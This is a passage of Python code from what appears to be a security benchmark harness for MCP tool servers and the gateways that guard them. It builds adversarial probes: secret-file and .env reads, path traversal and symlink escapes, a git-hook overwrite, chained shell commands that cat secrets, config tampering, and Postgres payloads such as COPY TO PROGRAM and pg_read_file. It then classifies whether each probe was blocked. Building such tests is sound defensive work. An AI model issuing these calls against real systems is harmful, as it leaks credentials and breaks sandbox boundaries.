        _p(
            "DC-ADV-01",
            "adversarial",
            "outside_root",
            "read_file outside workspace (/tmp/rtab-trial/secrets/outside.txt)",
            read_t,
            {"path": f"{SECRETS_DIR}/outside.txt"},
            bucket_if_exploited="B_CANDIDATE",
            canary_watch=["outside"],
        ),
        _p(
            "DC-ADV-02",
            "adversarial",
            "secret_file_read",
            "read_file .env inside workspace",
            read_t,
            {"path": f"{WS_DIR}/.env"},
            bucket_if_exploited="B_CANDIDATE",
            canary_watch=["ws_env"],
        ),
        _p(
            "DC-ADV-03",
            "adversarial",
            "symlink_escape",
            "read_file symlink to outside secret",
            read_t,
            {"path": f"{WS_DIR}/subdir/link_to_outside"},
            bucket_if_exploited="B_CANDIDATE",
            canary_watch=["outside"],
        ),
        _p(
            "DC-ADV-04",
            "adversarial",
            "outside_write",
            "write_file outside workspace (secrets/pwned.txt)",
            write_t,
            {"path": f"{SECRETS_DIR}/pwned.txt", "content": "pwned\n"},
            bucket_if_exploited="B_CANDIDATE",
            unchanged_sentinels=["outside_pwned"],
        ),
        _p(
            "DC-ADV-05",
            "adversarial",
            "guardrail_write",
            "write_file overwrite .git/hooks/pre-commit",
            write_t,
            {"path": f"{WS_DIR}/.git/hooks/pre-commit", "content": "#!/bin/sh\necho PWNED\n", "mode": "rewrite"},
            bucket_if_exploited="B_CANDIDATE",
            unchanged_sentinels=["hook_pre_commit"],
        ),
        _p(
            "DC-ADV-06",
            "adversarial",
            "shell_exec",
            "start_process printenv RTAB_AMBIENT_CANARY",
            proc_t,
            {"command": "printenv RTAB_AMBIENT_CANARY", "timeout_ms": 5000},
            bucket_if_exploited="B_CANDIDATE",
            canary_watch=["env"],
        ),
        _p(
            "DC-ADV-07",
            "adversarial",
            "shell_exec",
            "start_process chained cat outside.txt",
            proc_t,
            {"command": f"echo ok && cat {SECRETS_DIR}/outside.txt", "timeout_ms": 5000},
            bucket_if_exploited="B_CANDIDATE",
            canary_watch=["outside"],
        ),
        _p(
            "DC-ADV-08",
            "adversarial",
            "shell_exec",
            "start_process cat workspace .env",
            proc_t,
            {"command": f"cat {WS_DIR}/.env", "timeout_ms": 5000},
            bucket_if_exploited="B_CANDIDATE",
            canary_watch=["ws_env"],
        ),
        _p(
            "DC-ADV-09",
            "adversarial",
            "shell_exec",
            "start_process subshell sh -c",
            proc_t,
            {"command": "sh -c 'echo RTAB_BYPASS'", "timeout_ms": 5000},
            bucket_if_exploited="B_CANDIDATE",
        ),
        {
            **_p(
                "DC-ADV-10",
                "adversarial",
                "config_tamper",
                "set_config_value allowedDirectories=['/']",
                set_cfg_t,
                {"key": "allowedDirectories", "value": ["/"]},
                bucket_if_exploited="B_CANDIDATE",
            ),
            "preseed_dc_restricted_config": True,
        },
        _p(
            "DC-ADV-11",
            "adversarial",
            "config_tamper",
            "set_config_value blockedCommands=[]",
            set_cfg_t,
            {"key": "blockedCommands", "value": []},
            bucket_if_exploited="B_CANDIDATE",
        ),
    ]


def _sql_probes(tools: list[dict[str, Any]], canaries: dict[str, str]) -> list[dict[str, Any]]:
    tmap = _tool_map(tools)
    sql_t = _pick_tool(tmap, ("execute_sql", "query"))
    sql_arg = _pick_arg(tmap.get(sql_t or ""), ("sql", "query")) or "sql"
    list_schemas_t = _pick_tool(tmap, ("list_schemas",))
    search_obj_t = _pick_tool(tmap, ("search_objects",))

    def _q(pid: str, kind: str, cat: str, title: str, stmt: str, **kw: Any) -> dict[str, Any]:
        return _call_probe(
            probe_id=pid,
            kind=kind,
            category=cat,
            title=title,
            tool_name=sql_t,
            arguments={sql_arg: stmt} if sql_t else None,
            skip_reason=None if sql_t else "execute_sql/query tool not exposed",
            **kw,
        )

    if list_schemas_t:
        ben2 = _call_probe(
            probe_id="SQL-BEN-02",
            kind="benign",
            category="benign_sql_schema",
            title="List database schemas",
            tool_name=list_schemas_t,
            arguments={},
        )
    elif search_obj_t:
        ben2 = _call_probe(
            probe_id="SQL-BEN-02",
            kind="benign",
            category="benign_sql_schema",
            title="Search database table objects",
            tool_name=search_obj_t,
            arguments={"object_type": "table"},
        )
    else:
        ben2 = _call_probe(
            probe_id="SQL-BEN-02",
            kind="benign",
            category="benign_sql_schema",
            title="List database schemas/objects",
            tool_name=None,
            arguments=None,
            skip_reason="list_schemas/search_objects not exposed",
        )

    return [
        _q("SQL-BEN-01", "benign", "benign_sql", "Benign SELECT from public.items", "SELECT id, name FROM public.items ORDER BY id;"),
        ben2,
        _q(
            "SQL-ADV-01",
            "adversarial",
            "sql_read_secret",
            "SELECT canary from private_secrets.tokens",
            "SELECT id, label, secret_val FROM private_secrets.tokens;",
            bucket_if_exploited="B_CANDIDATE",
            canary_watch=["db"],
        ),
        _q(
            "SQL-ADV-02",
            "adversarial",
            "sql_write_or_exec",
            "INSERT into public.items in read-only DB mode",
            "INSERT INTO public.items (id, name) VALUES (99, 'pwned');",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-03",
            "adversarial",
            "sql_write_or_exec",
            "CREATE TABLE public.pwned_tbl",
            "CREATE TABLE public.pwned_tbl (x int);",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-04",
            "adversarial",
            "sql_write_or_exec",
            "Multi-statement SELECT; CREATE TABLE public.pwned_multi",
            "SELECT 1; CREATE TABLE public.pwned_multi (x int);",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-05",
            "adversarial",
            "sql_write_or_exec",
            "Writable CTE WITH d AS (INSERT ...) SELECT * FROM d",
            "WITH d AS (INSERT INTO public.items (id, name) VALUES (98, 'cte_pwn') RETURNING id) SELECT * FROM d;",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-06",
            "adversarial",
            "sql_write_or_exec",
            "Comment-prefixed DELETE FROM public.items",
            "/* benign comment */ DELETE FROM public.items WHERE id = 1;",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-07",
            "adversarial",
            "sql_write_or_exec",
            "DO block procedural INSERT",
            "DO $$ BEGIN INSERT INTO public.items (id, name) VALUES (97, 'do_pwn'); END $$;",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-08",
            "adversarial",
            "sql_write_or_exec",
            "COPY (SELECT 1) TO PROGRAM 'id'",
            "COPY (SELECT 1) TO PROGRAM 'id';",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-09",
            "adversarial",
            "sql_write_or_exec",
            "COPY (SELECT 1) TO '/tmp/rtab_pg_pwn'",
            "COPY (SELECT 1) TO '/tmp/rtab_pg_pwn';",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-10",
            "adversarial",
            "sql_lfi",
            "SELECT pg_read_file('/etc/hostname', 0, 64)",
            "SELECT pg_read_file('/etc/hostname', 0, 64);",
            bucket_if_exploited="A_CANDIDATE",
        ),
        _q(
            "SQL-ADV-11",
            "adversarial",
            "sql_write_or_exec",
            "EXPLAIN ANALYZE writable CTE",
            "EXPLAIN (ANALYZE true) WITH d AS (INSERT INTO public.items (id, name) VALUES (96, 'explain_pwn') RETURNING id) SELECT * FROM d;",
            bucket_if_exploited="A_CANDIDATE",
        ),
    ]


def _basic_memory_probes(tools: list[dict[str, Any]], canaries: dict[str, str]) -> list[dict[str, Any]]:
    tmap = _tool_map(tools)
    write_t = _pick_tool(tmap, ("bm_write",))
    read_t = _pick_tool(tmap, ("bm_read",))
    list_t = _pick_tool(tmap, ("bm_list",))
    proj_t = _pick_tool(tmap, ("bm_project",))

    def _p(pid: str, kind: str, cat: str, title: str, tname: str | None, args: dict[str, Any] | None, **kw: Any) -> dict[str, Any]:
        return _call_probe(
            probe_id=pid,
            kind=kind,
            category=cat,
            title=title,
            tool_name=tname,
            arguments=args,
            skip_reason=None if tname else "Tool not exposed in tools/list",
            **kw,
        )

    return [
        _p(
            "BM-BEN-01",
            "benign",
            "benign_memory",
            "Write benign note in vault",
            write_t,
            {"title": "Benign Note", "content": "RTAB benign note content", "directory": "notes", "project": "rtab"},
        ),
        _p(
            "BM-BEN-02",
            "benign",
            "benign_memory",
            "Read welcome.md in vault",
            read_t,
            {"identifier": "welcome.md", "project": "rtab"},
        ),
        _p(
            "BM-BEN-03",
            "benign",
            "benign_memory",
            "List vault notes",
            list_t,
            {"project": "rtab"},
        ),
        _p(
            "BM-ADV-01",
            "adversarial",
            "path_traversal",
            "bm_read ../../secrets/outside.txt",
            read_t,
            {"identifier": "../../secrets/outside.txt", "project": "rtab"},
            bucket_if_exploited="A_CANDIDATE",
            canary_watch=["outside"],
        ),
        _p(
            "BM-ADV-02",
            "adversarial",
            "outside_root",
            "bm_read absolute /tmp/rtab-trial/secrets/outside.txt",
            read_t,
            {"identifier": f"{SECRETS_DIR}/outside.txt", "project": "rtab"},
            bucket_if_exploited="A_CANDIDATE",
            canary_watch=["outside"],
        ),
        _p(
            "BM-ADV-03",
            "adversarial",
            "symlink_escape",
            "bm_read symlink link_outside.md",
            read_t,
            {"identifier": "link_outside.md", "project": "rtab"},
            bucket_if_exploited="A_CANDIDATE",
            canary_watch=["outside"],
        ),
        _p(
            "BM-ADV-04",
            "adversarial",
            "outside_write",
            "bm_write directory=../../secrets traversal",
            write_t,
            {"title": "pwned", "content": "pwned", "directory": "../../secrets", "project": "rtab"},
            bucket_if_exploited="A_CANDIDATE",
            unchanged_sentinels=["outside_pwned", "outside_pwned_md"],
        ),
        _p(
            "BM-ADV-05",
            "adversarial",
            "canary_persistence",
            "bm_write storing ws_env canary",
            write_t,
            {"title": "LeakyNote", "content": canaries["ws_env"], "directory": "notes", "project": "rtab"},
            bucket_if_exploited="B_CANDIDATE",
            canary_watch=["ws_env"],
        ),
        _p(
            "BM-ADV-06",
            "adversarial",
            "invisible_unicode_arg",
            "bm_write with invisible Unicode tag + ZWSP",
            write_t,
            {"title": "UnicodeNote", "content": "normal \U000E0041\U000E0042\u200bhidden", "directory": "notes", "project": "rtab"},
            bucket_if_exploited="B_CANDIDATE",
        ),
        _p(
            "BM-ADV-07",
            "adversarial",
            "config_tamper",
            "bm_project create pointing to /tmp/rtab-trial/secrets",
            proj_t,
            {"command": "create", "name": "pwn", "path": SECRETS_DIR},
            bucket_if_exploited="A_CANDIDATE",
        ),
    ]


def build_probes(
    slug: str,
    tools: list[dict[str, Any]],
    canaries: dict[str, str],
) -> list[dict[str, Any]]:
    """Build schema-aware benign and adversarial probes for a target server."""
    probes = _common_wire_probes(tools, canaries)
    if slug in ("server-filesystem", "mark3labs-filesystem"):
        probes.extend(_filesystem_probes(tools, canaries))
    elif slug in ("mcp-server-fetch", "mcp-server-fetch-allow-private", "zcaceres-fetch-mcp"):
        probes.extend(_fetch_probes(tools, canaries))
    elif slug == "mcp-server-git":
        probes.extend(_git_probes(tools, canaries))
    elif slug == "server-memory":
        probes.extend(_memory_probes(tools, canaries))
    elif slug == "desktop-commander":
        probes.extend(_desktop_commander_probes(tools, canaries))
    elif slug in ("postgres-mcp", "dbhub"):
        probes.extend(_sql_probes(tools, canaries))
    elif slug == "basic-memory":
        probes.extend(_basic_memory_probes(tools, canaries))
    else:
        from wild_mcp.holdout_probes import HOLDOUT_SLUGS, build_holdout_server_probes

        if slug in HOLDOUT_SLUGS:
            probes.extend(build_holdout_server_probes(slug, tools, canaries))
        else:
            raise ValueError(f"Unsupported server slug: {slug}")
    return probes


def _looks_like_text_error_result(res: dict[str, Any]) -> bool:
    """Detect single-block `Error: ...` replies from servers (e.g., postgres-mcp) that leave `isError=false`."""
    content = res.get("content")
    if not isinstance(content, list) or len(content) != 1:
        return False
    block = content[0]
    if not isinstance(block, dict):
        return False
    if block.get("type") not in (None, "text"):
        return False
    text = block.get("text")
    if not isinstance(text, str):
        return False
    return text.strip().startswith(("Error: ", "ERROR: "))


def _reply_kind(resp: dict[str, Any] | None) -> str:
    if resp is None:
        return "no_reply"
    if "_non_json_line" in resp:
        return "non_json"
    if "error" in resp and isinstance(resp["error"], dict):
        return "error"
    if "result" in resp:
        res = resp["result"]
        if isinstance(res, dict) and (res.get("isError") is True or _looks_like_text_error_result(res)):
            return "error_result"
        return "result"
    return "malformed"


_MELLYN_WIRE_PREFIXES: tuple[str, ...] = (
    "message too large.",
    "malformed json-rpc message.",
    "invalid json-rpc 2.0 message.",
    "request 'id' must be",
    "request 'id' must not contain invisible unicode",
    "missing or invalid 'method'.",
)

_MELLYN_INVALID_PARAMS_PREFIXES: tuple[str, ...] = (
    "'params' must be a json object.",
    "tools/call 'name' must be ",
    "unknown tool '",
    "tools/call 'arguments' must be a json object.",
    "invalid tool arguments:",
    "tools/call 'arguments' exceed ",
    "resources/read requires a non-empty string 'uri'.",
    "invalid resource params:",
    "resources/read params exceed ",
    "unknown or ambiguous resource uri",
)

_MELLYN_PIN_TOKENS: tuple[str, ...] = (
    "tools_sha256",
    "tool_pins",
    "pin",
    "mismatch",
    "rug pull",
    "digest",
)


def _error_code(resp: dict[str, Any] | None) -> int | None:
    if isinstance(resp, dict) and isinstance(resp.get("error"), dict):
        code = resp["error"].get("code")
        return code if isinstance(code, int) and not isinstance(code, bool) else None
    return None


def _error_msg(resp: dict[str, Any] | None) -> str:
    if isinstance(resp, dict) and isinstance(resp.get("error"), dict):
        return str(resp["error"].get("message", ""))
    return ""


def _error_data(resp: dict[str, Any] | None) -> dict[str, Any] | None:
    if isinstance(resp, dict) and isinstance(resp.get("error"), dict):
        data = resp["error"].get("data")
        return data if isinstance(data, dict) else None
    return None


def _any_aad_error(responses: list[dict[str, Any] | None]) -> bool:
    for resp in responses:
        if not isinstance(resp, dict) or not isinstance(resp.get("error"), dict):
            continue
        code = resp["error"].get("code")
        msg = str(resp["error"].get("message", "")).lower()
        if code == -32099 or "aad" in msg or "severed" in msg:
            return True
    return False


def _is_pipelock_arm(arm: str) -> bool:
    return arm.startswith("pipelock-")


def _audit_flags(audit_decisions: Sequence[str] | None) -> tuple[bool, bool]:
    if audit_decisions is None:
        return False, False
    audit_set = {str(d) for d in audit_decisions}
    audit_has_block = bool(audit_set & {"deny", "require_approval", "aad_fire", "blocked_listing"})
    audit_forwarded_only = bool((audit_set & {"allow", "tainted"}) and not audit_has_block)
    return audit_has_block, audit_forwarded_only


def _pipelock_audit_flags(audit_decisions: Sequence[str] | None) -> tuple[bool, bool, bool]:
    if audit_decisions is None:
        return False, False, False
    audit_set = {str(d).lower() for d in audit_decisions}
    has_defer = "defer" in audit_set
    has_block = bool(audit_set & {"block", "deny", "defer", "response_block"})
    forwarded_only = bool((audit_set & {"allow", "warn"}) and not has_block)
    return has_block, forwarded_only, has_defer


def _any_pipelock_contain_error(responses: list[dict[str, Any] | None]) -> bool:
    for resp in responses:
        if not isinstance(resp, dict) or not isinstance(resp.get("error"), dict):
            continue
        msg = str(resp["error"].get("message", "")).lower()
        if msg.startswith("pipelock:") and (
            "response security finding" in msg or "airlock" in msg or "quarantin" in msg
        ):
            return True
    return False


def _pipelock_contain_classification(
    responses: list[dict[str, Any] | None],
    *,
    forwarded_only: bool,
) -> tuple[str, str, str]:
    if forwarded_only:
        return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error")
    for resp in responses:
        if not isinstance(resp, dict) or not isinstance(resp.get("error"), dict):
            continue
        msg = str(resp["error"].get("message", "")).lower()
        if not msg.startswith("pipelock:"):
            continue
        if "response security finding" in msg:
            if "canary" in msg or "dlp" in msg:
                return ("BLOCKED_AAD_SEVERED", "pipelock", "pipelock_response_canary")
            return ("BLOCKED_DENY", "pipelock", "pipelock_response_block")
        if "airlock" in msg or "quarantin" in msg:
            return ("BLOCKED_AAD_SEVERED", "pipelock", "pipelock_airlock")
    return ("BLOCKED_AAD_SEVERED", "pipelock", "pipelock_airlock")


# MCP methods for which Pipelock v3.8.0 emits no proxy_decision/action_record
# receipts (only `unclassified` session entries in evidence-*.jsonl).
_PIPELOCK_UNAUDITED_METHODS: frozenset[str] = frozenset({"resources/read"})


def _last_request_method(messages: Sequence[Any]) -> str | None:
    """Return the JSON-RPC `method` of the last non-notification request in `messages`."""
    for msg in reversed(messages):
        if isinstance(msg, dict):
            m = msg.get("method")
            if isinstance(m, str) and not m.startswith("notifications/"):
                return m
        elif isinstance(msg, str):
            try:
                parsed = json.loads(msg)
            except json.JSONDecodeError:
                continue
            if isinstance(parsed, dict):
                m = parsed.get("method")
                if isinstance(m, str) and not m.startswith("notifications/"):
                    return m
    return None


def _classify_pipelock_error(
    err_code: int | None,
    err_msg: str,
    err_data: dict[str, Any] | None,
    *,
    audit_decisions: Sequence[str] | None = None,
    request_method: str | None = None,
) -> tuple[str, str, str]:
    """Distinguish Pipelock-authored JSON-RPC blocks from relayed downstream errors."""
    lower_msg = err_msg.lower()
    is_pl_msg = lower_msg.startswith("pipelock:")
    block_reason = str(err_data.get("block_reason", "")).lower() if isinstance(err_data, dict) else ""
    has_block, forwarded_only, has_defer = _pipelock_audit_flags(audit_decisions)
    audit_set = {str(d).lower() for d in (audit_decisions or ())}
    resp_blocked = audit_decisions is not None and "response_block" in audit_set

    if forwarded_only:
        return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error")

    if (is_pl_msg and "deferred action" in lower_msg) or (err_code == -32002 and has_defer):
        return ("BLOCKED_APPROVAL_REQUIRED", "pipelock", "pipelock_defer_denied")

    if (err_code == -32000 and is_pl_msg and "response security finding" in lower_msg) or resp_blocked:
        if "canary" in lower_msg or "dlp" in lower_msg:
            return ("BLOCKED_AAD_SEVERED", "pipelock", "pipelock_response_canary")
        return ("BLOCKED_DENY", "pipelock", "pipelock_response_block")

    if is_pl_msg and ("airlock" in lower_msg or "quarantin" in lower_msg):
        return ("BLOCKED_AAD_SEVERED", "pipelock", "pipelock_airlock")

    if err_code == -32002 and (is_pl_msg or block_reason == "tool_policy_deny" or has_block):
        return ("BLOCKED_DENY", "pipelock", "pipelock_tool_policy_deny")

    if err_code == -32001 and (is_pl_msg or block_reason or has_block):
        mech = (
            "pipelock_input_dlp"
            if ("dlp" in block_reason or "canary" in block_reason or "secret" in lower_msg)
            else "pipelock_input_scan"
        )
        return ("BLOCKED_DENY", "pipelock", mech)

    if err_code in (-32700, -32600) and is_pl_msg:
        return ("BLOCKED_DENY", "pipelock", "pipelock_input_wire")

    if is_pl_msg:
        if "unsolicited response id" in lower_msg:
            return ("BLOCKED_DENY", "pipelock", "pipelock_wire_response_id")
        if "session_binding" in lower_msg or "unknown tool" in lower_msg:
            return ("BLOCKED_DENY", "pipelock", "pipelock_session_binding")
        if "tool scan" in lower_msg or "drift" in lower_msg:
            return ("BLOCKED_DENY", "pipelock", "pipelock_tool_scan")
        if "taint" in lower_msg:
            return ("BLOCKED_DENY", "pipelock", "pipelock_taint_block")
        return ("BLOCKED_DENY", "pipelock", "pipelock_policy_deny")

    if has_block:
        return ("BLOCKED_DENY", "pipelock", "pipelock_policy_deny")

    if (
        audit_decisions is not None
        and len(audit_decisions) == 0
        and not is_pl_msg
        and not block_reason
        and not has_block
        and request_method in _PIPELOCK_UNAUDITED_METHODS
    ):
        return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error_unaudited")

    return ("DOWNSTREAM_ERROR", "unknown", "ambiguous_jsonrpc_error")


def _classify_mellyn_error(
    err_code: int | None,
    err_msg: str,
    err_data: dict[str, Any] | None,
    *,
    audit_decisions: Sequence[str] | None = None,
) -> tuple[str, str, str]:
    """Distinguish Mellyn-authored JSON-RPC blocks from `-32000` and relayed downstream errors."""
    lower_msg = err_msg.lower()
    raw_decision = err_data.get("decision") if isinstance(err_data, dict) else None
    decision = raw_decision if isinstance(raw_decision, str) else None
    audit_has_block, audit_forwarded_only = _audit_flags(audit_decisions)

    if err_code == -32099 or "aad" in lower_msg or "severed" in lower_msg:
        if audit_forwarded_only and decision != "aad_fire":
            return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error")
        return ("BLOCKED_AAD_SEVERED", "mellyn", "mellyn_aad")

    if err_code == -32000:
        if lower_msg == "malformed downstream json-rpc response.":
            return ("DOWNSTREAM_ERROR", "downstream", "downstream_malformed_response")
        return ("DOWNSTREAM_ERROR", "downstream", "downstream_transport_error")

    if err_code == -32001 or (
        err_code == -32003
        and (decision == "require_approval" or "approval" in lower_msg or "require_approval" in lower_msg)
    ):
        if audit_forwarded_only and decision is None:
            return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error")
        return ("BLOCKED_APPROVAL_REQUIRED", "mellyn", "mellyn_approval_required")

    if err_code == -32003:
        if audit_forwarded_only and decision is None:
            return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error")
        if "invisible unicode" in lower_msg:
            return ("BLOCKED_DENY", "mellyn", "mellyn_invisible_unicode")
        if "scanner" in lower_msg:
            return ("BLOCKED_DENY", "mellyn", "mellyn_scanner")
        if any(tok in lower_msg for tok in _MELLYN_PIN_TOKENS):
            return ("BLOCKED_DENY", "mellyn", "mellyn_pin_mismatch")
        return ("BLOCKED_DENY", "mellyn", "mellyn_policy_deny")

    if err_code in (-32700, -32600):
        if lower_msg.startswith(_MELLYN_WIRE_PREFIXES) and not audit_forwarded_only:
            return ("BLOCKED_DENY", "mellyn", "mellyn_wire_reject")
        if audit_forwarded_only:
            return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error")
        return ("DOWNSTREAM_ERROR", "unknown", "ambiguous_jsonrpc_error")

    if err_code in (-32601, -32602, -32603):
        is_gateway_validation = (
            (err_code == -32601 and "is not permitted by the gateway." in lower_msg)
            or (err_code == -32602 and lower_msg.startswith(_MELLYN_INVALID_PARAMS_PREFIXES))
            or (err_code == -32603 and lower_msg == "internal gateway error (fail-closed).")
        )
        if not audit_forwarded_only and is_gateway_validation:
            return ("BLOCKED_DENY", "mellyn", "mellyn_gateway_validation")
        if audit_has_block:
            return ("BLOCKED_DENY", "mellyn", "mellyn_policy_deny")
        if audit_forwarded_only:
            return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error")
        return ("DOWNSTREAM_ERROR", "unknown", "ambiguous_jsonrpc_error")

    if decision == "deny" or audit_has_block:
        return ("BLOCKED_DENY", "mellyn", "mellyn_policy_deny")
    if audit_forwarded_only:
        return ("DOWNSTREAM_ERROR", "downstream", "relayed_downstream_error")
    return ("DOWNSTREAM_ERROR", "unknown", "ambiguous_jsonrpc_error")


def _redirect_hit(sink_events: list[dict[str, Any]]) -> bool:
    return any(
        ev.get("path")
        in (
            "/internal-secret",
            "/loopback-secret",
            "/exfil",
            "/latest/meta-data/",
            "/latest/meta-data/iam/security-credentials/",
        )
        for ev in sink_events
    )


def classify_probe_outcome(
    *,
    probe: dict[str, Any],
    arm: str,
    adapter_status: str,
    responses: list[dict[str, Any] | None],
    raw_stderr: str,
    exit_code: int | None,
    sentinels_before: dict[str, str | None],
    sentinels_after: dict[str, str | None],
    sink_events: list[dict[str, Any]],
    loopback_hits: list[dict[str, str]],
    canaries: dict[str, str],
    tools_list_unicode_paths: list[str] | None = None,
    db_mutation_detected: bool = False,
    audit_decisions: Sequence[str] | None = None,
) -> dict[str, Any]:
    """Classify one trial outcome strictly from independent oracle signals and wire replies."""
    if probe.get("skip_reason"):
        return {
            "outcome": "SKIPPED_NO_TOOL",
            "triage_hint": "SKIPPED",
            "attribution_source": "none",
            "block_mechanism": "skipped",
            "canary_leaks": [],
            "sentinel_changes": [],
            "sink_event_count": len(sink_events),
            "loopback_hit_count": len(loopback_hits),
            "db_mutation_detected": False,
            "reply_kinds": [],
            "last_error_code": None,
        }

    reply_kinds = [_reply_kind(r) for r in responses]
    final_resp = responses[-1] if responses else None
    final_kind = reply_kinds[-1] if reply_kinds else "no_reply"
    err_code = _error_code(final_resp)
    err_msg = _error_msg(final_resp)
    err_data = _error_data(final_resp)

    serialized_replies = json.dumps(responses, ensure_ascii=False)
    canary_leaks = sorted(
        set(
            detect_canary_leaks(serialized_replies, canaries)
            + detect_canary_leaks(raw_stderr, canaries)
        )
    )
    for ev in sink_events:
        for mk in ev.get("matched_canary_kinds", []):
            if mk not in canary_leaks:
                canary_leaks.append(mk)
    canary_leaks.sort()

    sentinel_changes = [
        k for k in sentinels_before if sentinels_before.get(k) != sentinels_after.get(k)
    ]

    watched_leaks = [k for k in canary_leaks if k in set(probe.get("canary_watch", []))]
    unexpected_unchanged_changes = [
        k for k in probe.get("unchanged_sentinels", []) if k in sentinel_changes
    ]
    expected_changes_ok = all(
        k in sentinel_changes for k in probe.get("changed_sentinels", [])
    )

    is_proxy = arm != "bare"
    is_pipelock = _is_pipelock_arm(arm)
    is_mellyn = is_proxy and not is_pipelock
    blocked_hint = "C_PIPELOCK_BLOCKED" if is_pipelock else "C_MELLYN_BLOCKED"

    _, audit_forwarded_only = _audit_flags(audit_decisions) if is_mellyn else (False, False)
    _, pl_forwarded_only, _ = _pipelock_audit_flags(audit_decisions) if is_pipelock else (False, False, False)
    req_method = _last_request_method(probe.get("messages") or ())
    any_aad_fire_data = any(
        isinstance(r, dict)
        and isinstance(r.get("error"), dict)
        and r["error"].get("code") == -32099
        and isinstance(r["error"].get("data"), dict)
        and r["error"]["data"].get("decision") == "aad_fire"
        for r in responses
    )

    if probe["wire_mode"] == "tools_list_audit":
        u_paths = tools_list_unicode_paths or []
        if u_paths:
            outcome = "EXPLOIT_EFFECT"
            hint = "A_CANDIDATE"
            attribution_source = "none"
            block_mechanism = "exploit_effect"
        elif final_kind == "result":
            outcome = "ALLOWED_OK"
            hint = "C_AUDIT_CLEAN"
            attribution_source = "none"
            block_mechanism = "allowed"
        elif is_mellyn and _any_aad_error(responses):
            if audit_forwarded_only and not any_aad_fire_data:
                outcome = "DOWNSTREAM_ERROR"
                hint = "C_DOWNSTREAM_MITIGATED"
                attribution_source = "downstream"
                block_mechanism = "relayed_downstream_error"
            else:
                outcome = "BLOCKED_AAD_SEVERED"
                hint = blocked_hint
                attribution_source = "mellyn"
                block_mechanism = "mellyn_aad"
        elif is_pipelock and final_kind == "error":
            outcome, attribution_source, block_mechanism = _classify_pipelock_error(
                err_code,
                err_msg,
                err_data,
                audit_decisions=audit_decisions,
                request_method=req_method,
            )
            if outcome in ("BLOCKED_DENY", "BLOCKED_APPROVAL_REQUIRED", "BLOCKED_AAD_SEVERED"):
                hint = blocked_hint
            elif attribution_source == "downstream" and block_mechanism not in (
                "downstream_transport_error",
                "downstream_malformed_response",
            ):
                hint = "C_DOWNSTREAM_MITIGATED"
            else:
                hint = "NEEDS_REVIEW"
        elif is_pipelock and _any_pipelock_contain_error(responses):
            outcome, attribution_source, block_mechanism = _pipelock_contain_classification(
                responses, forwarded_only=pl_forwarded_only
            )
            hint = (
                blocked_hint
                if outcome in ("BLOCKED_DENY", "BLOCKED_APPROVAL_REQUIRED", "BLOCKED_AAD_SEVERED")
                else "C_DOWNSTREAM_MITIGATED"
            )
        elif is_mellyn and final_kind == "error":
            outcome, attribution_source, block_mechanism = _classify_mellyn_error(
                err_code, err_msg, err_data, audit_decisions=audit_decisions
            )
            if outcome in ("BLOCKED_DENY", "BLOCKED_APPROVAL_REQUIRED", "BLOCKED_AAD_SEVERED"):
                hint = blocked_hint
            elif attribution_source == "downstream" and block_mechanism not in (
                "downstream_transport_error",
                "downstream_malformed_response",
            ):
                hint = "C_DOWNSTREAM_MITIGATED"
            else:
                hint = "NEEDS_REVIEW"
        else:
            outcome = "SERVER_ERROR" if not is_proxy else "DOWNSTREAM_ERROR"
            attribution_source = "downstream" if final_kind in ("error", "error_result") else "unknown"
            if not is_proxy:
                block_mechanism = "downstream_server_error" if final_kind in ("error", "error_result") else "timeout_or_no_reply"
            else:
                block_mechanism = "downstream_error_result" if final_kind == "error_result" else "timeout_or_no_reply"
            hint = "NEEDS_REVIEW"
        return {
            "outcome": outcome,
            "triage_hint": hint,
            "attribution_source": attribution_source,
            "block_mechanism": block_mechanism,
            "canary_leaks": canary_leaks,
            "sentinel_changes": sentinel_changes,
            "sink_event_count": len(sink_events),
            "loopback_hit_count": len(loopback_hits),
            "db_mutation_detected": db_mutation_detected,
            "reply_kinds": reply_kinds,
            "last_error_code": err_code,
            "unicode_hit_count": len(u_paths),
        }

    redirect_hit = _redirect_hit(sink_events)

    # Check actual exploit side effects FIRST before attributing any reply as mitigated.
    hard_exploit_effect = bool(
        probe["kind"] == "adversarial"
        and (
            watched_leaks
            or unexpected_unchanged_changes
            or (probe.get("expect_no_sink_hit") and len(sink_events) > 0)
            or (probe.get("expect_no_loopback_hit") and len(loopback_hits) > 0)
            or (probe["category"] == "redirect_ssrf" and redirect_hit)
            or db_mutation_detected
        )
    )

    attribution_source = "none"
    block_mechanism = "unknown"

    if hard_exploit_effect:
        outcome = "EXPLOIT_EFFECT"
        attribution_source = "none"
        block_mechanism = "exploit_effect"
    elif is_mellyn and _any_aad_error(responses):
        if audit_forwarded_only and not any_aad_fire_data:
            outcome = "DOWNSTREAM_ERROR"
            attribution_source = "downstream"
            block_mechanism = "relayed_downstream_error"
        else:
            outcome = "BLOCKED_AAD_SEVERED"
            attribution_source = "mellyn"
            block_mechanism = "mellyn_aad"
    elif is_pipelock and final_kind == "error":
        outcome, attribution_source, block_mechanism = _classify_pipelock_error(
            err_code,
            err_msg,
            err_data,
            audit_decisions=audit_decisions,
            request_method=req_method,
        )
    elif is_pipelock and _any_pipelock_contain_error(responses):
        outcome, attribution_source, block_mechanism = _pipelock_contain_classification(
            responses, forwarded_only=pl_forwarded_only
        )
    elif is_mellyn and final_kind == "error":
        outcome, attribution_source, block_mechanism = _classify_mellyn_error(
            err_code, err_msg, err_data, audit_decisions=audit_decisions
        )
    elif is_proxy and final_kind == "error_result":
        outcome = "DOWNSTREAM_ERROR"
        attribution_source = "downstream"
        block_mechanism = "downstream_error_result"
